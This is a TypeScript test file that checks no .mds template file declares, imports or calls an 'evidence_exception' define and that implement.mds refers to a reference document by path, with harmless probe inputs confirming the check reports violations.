/** Named collector: the src .mds files that import or call `evidence_exception`, or declare it. */
function collectExceptionUsers(sources: ReadonlyArray<{ name: string; content: string }>): string[] {
  return sources
    .filter(s => /^@import\b[^\n]*\bevidence_exception\b/m.test(s.content)
      || s.content.includes(`{{${DEFINE}()}}`)
      || s.content.includes(`@define ${DEFINE}(`))
    .map(s => s.name)
    .sort()
}

describe('the exception grammar is a reference /implement reads on demand, not a define', () => {
  it('no .mds file declares, imports or calls evidence_exception(), and implement.mds reads the reference by path', () => {
    const sources = walkFiles(path.join(ROOT, 'src'), f => f.endsWith('.mds')).map(f => ({
      name: path.basename(f, '.mds'),
      content: readFileSync(f, 'utf-8'),
    }))
    expect(sources.length, 'the src/ .mds walk found nothing').toBeGreaterThanOrEqual(20)
    expect(collectExceptionUsers(sources)).toEqual([])
    const implement = sources.find(s => s.name === 'implement')!
    // The source names the file under `{ref_dir}`, which one paragraph binds to the references folder under the resolved directory.
    expect(implement.content).toContain('{ref_dir}/implement-evidence-asks.md')
    expect(implement.content).toContain('`{ref_dir}` is `<that directory>/skills/devflow:agent-references/references/commands`')
  })

  it('known-bad probes: a caller, an importer and a re-declared define are each reported', () => {
    expect(collectExceptionUsers([
      { name: 'implement', content: `{{${DEFINE}()}}` },
      { name: 'code-review', content: `@import { ${DEFINE} } from "./_partials/_evidence_policy.mds"` },
      { name: '_evidence_policy', content: `@define ${DEFINE}():` },
    ])).toEqual(['_evidence_policy', 'code-review', 'implement'])
  })
})
